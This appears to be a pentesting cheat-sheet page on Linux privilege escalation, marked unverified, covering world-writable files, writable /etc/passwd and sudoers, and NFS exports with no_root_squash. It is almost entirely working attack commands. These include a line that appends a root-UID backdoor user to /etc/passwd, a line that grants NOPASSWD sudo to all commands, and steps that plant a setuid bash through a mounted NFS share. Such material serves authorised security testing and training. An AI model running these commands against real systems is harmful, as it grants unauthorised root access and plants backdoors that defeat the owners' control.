---
title: Weak permissions and NFS
description: World-writable files, a writable /etc/passwd or sudoers, and NFS exports with no_root_squash.
status: unverified
origin: privilege-escalation/linux-privesc.md §7, §9
related:
  - linux-privilege-escalation/cron-services-path
  - information-gathering/service-enumeration
---

## Writable files / weak permissions

```bash
# World-writable files & dirs
find / -writable -type d 2>/dev/null
find / -perm -o+w -type f 2>/dev/null | grep -vE "^/proc|^/sys"
# Writable files owned by root
find / -user root -perm -o+w -type f 2>/dev/null

# /etc/passwd writable → add a root user
openssl passwd -1 -salt x pass123        # or: perl -le 'print crypt("pass123","aa")'
echo 'hacker:$1$x$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hacker

# Writable /etc/sudoers or /etc/sudoers.d/*
echo 'USER ALL=(ALL) NOPASSWD: ALL' >> /etc/sudoers.d/pwn
```

## NFS root squash

```bash
cat /etc/exports; showmount -e TARGET_IP
# If an export has no_root_squash:
attacker# mount -o rw TARGET_IP:/share /mnt
attacker# cp /bin/bash /mnt/bash; chmod +s /mnt/bash
victim$  /share/bash -p
```
